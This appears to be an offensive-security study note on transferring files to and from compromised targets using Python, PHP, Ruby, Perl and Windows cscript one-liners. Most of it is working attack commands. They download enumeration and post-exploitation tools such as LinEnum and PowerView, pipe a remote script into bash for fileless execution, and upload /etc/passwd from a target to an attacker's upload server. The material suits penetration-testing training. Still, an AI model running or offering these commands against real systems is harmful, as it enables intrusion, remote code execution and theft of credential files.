# Section 4: Transferring Files with Code (Theory & Commands)

## 1. Overview
When standard file transfer utilities (`wget`, `curl`, PowerShell, or `certutil`) are missing or blocked on a target host, installed **programming languages** and **built-in OS scripting engines** can be used to download and upload files via one-line commands.

---

## 2. Common Target Languages & CLI Flags

| Language | CLI Flag | Common Target OS | Built-in Module / Mechanism |
| :--- | :--- | :--- | :--- |
| **Python 2 / 3** | `-c` | Linux & Windows | `urllib` / `urllib.request` (download) & `requests` (upload) |
| **PHP** | `-r` | Linux (Web Servers) | `file_get_contents()`, `file_put_contents()`, `fopen()`, `@file()` |
| **Ruby** | `-e` | Linux | `net/http` (`Net::HTTP.get`) |
| **Perl** | `-e` | Linux | `LWP::Simple` (`getstore`) |

---

## 3. Linux One-Liner Downloads

### Python 3 & Python 2.7
* **Concept:** Uses Python's built-in `urllib` library to fetch remote files over HTTP/HTTPS.

**Target Linux (Python 3):**
~~~bash
python3 -c 'import urllib.request;urllib.request.urlretrieve("https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh", "LinEnum.sh")'
~~~

**Target Linux (Python 2.7):**
~~~bash
python2.7 -c 'import urllib;urllib.urlretrieve("https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh", "LinEnum.sh")'
~~~

---

### PHP (Disk Save, Chunked Stream & Fileless Execution)
* **Concept:** PHP CLI (`-r`) is common on web servers and can save files to disk or pipe remote scripts straight into `bash` in memory (requires `allow_url_fopen` enabled).

**Download via `file_get_contents()`:**
~~~bash
php -r '$file = file_get_contents("https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh"); file_put_contents("LinEnum.sh",$file);'
~~~

**Download via `fopen()` (1024-Byte Buffer):**
~~~bash
php -r 'const BUFFER = 1024; $fremote = fopen("https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh", "rb"); $flocal = fopen("LinEnum.sh", "wb"); while ($buffer = fread($fremote, BUFFER)) { fwrite($flocal, $buffer); } fclose($flocal); fclose($fremote);'
~~~

**Fileless Execution (Pipe Directly to Bash):**
~~~bash
php -r '$lines = @file("https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh"); foreach ($lines as $line_num => $line) { echo $line; }' | bash
~~~

---

### Ruby & Perl
* **Concept:** Both languages use `-e` to execute single-line HTTP download commands when Python or PHP are unavailable.

**Ruby Download:**
~~~bash
ruby -e 'require "net/http"; File.write("LinEnum.sh", Net::HTTP.get(URI.parse("https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh")))'
~~~

**Perl Download:**
~~~bash
perl -e 'use LWP::Simple; getstore("https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh", "LinEnum.sh");'
~~~

---

## 4. Windows Native Scripting (`cscript.exe`)
* **Concept:** Every desktop release of Windows since Windows 98 includes **`cscript.exe`**, which natively runs **JavaScript (`.js`)** and **VBScript (`.vbs`)**. These scripts use Windows COM/ActiveX objects (`WinHttpRequest` or `XMLHTTP`) to download files and `ADODB.Stream` to write binary data to disk. `/nologo` suppresses the Microsoft banner.

### Method A — JavaScript (`wget.js`)
**Step 1 — Save as `wget.js` on Target Windows:**
~~~javascript
var WinHttpReq = new ActiveXObject("WinHttp.WinHttpRequest.5.1");
WinHttpReq.Open("GET", WScript.Arguments(0), /*async=*/false);
WinHttpReq.Send();
BinStream = new ActiveXObject("ADODB.Stream");
BinStream.Type = 1;
BinStream.Open();
BinStream.Write(WinHttpReq.ResponseBody);
BinStream.SaveToFile(WScript.Arguments(1));
~~~

**Step 2 — Run via `cscript.exe` (Target Windows):**
~~~cmd
cscript.exe /nologo wget.js https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/dev/Recon/PowerView.ps1 PowerView.ps1
~~~

### Method B — VBScript (`wget.vbs`)
**Step 1 — Save as `wget.vbs` on Target Windows:**
~~~vbscript
dim xHttp: Set xHttp = createobject("Microsoft.XMLHTTP")
dim bStrm: Set bStrm = createobject("Adodb.Stream")
xHttp.Open "GET", WScript.Arguments.Item(0), False
xHttp.Send

with bStrm
    .type = 1
    .open
    .write xHttp.responseBody
    .savetofile WScript.Arguments.Item(1), 2
end with
~~~

**Step 2 — Run via `cscript.exe` (Target Windows):**
~~~cmd
cscript.exe /nologo wget.vbs https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/dev/Recon/PowerView.ps1 PowerView2.ps1
~~~

---

## 5. Upload Operations Using Python 3 (`requests`)
* **Concept:** Python's `requests` library sends `HTTP POST` requests (`multipart/form-data`) to upload local files from a compromised machine to a Python `uploadserver` running on the attack host.

**Step 1 — Attack Host (Start Upload Server):**
~~~bash
python3 -m uploadserver
~~~

**Step 2 — Target Machine (Upload File):**
~~~bash
python3 -c 'import requests;requests.post("http://192.168.49.128:8000/upload",files={"files":open("/etc/passwd","rb")})'
~~~
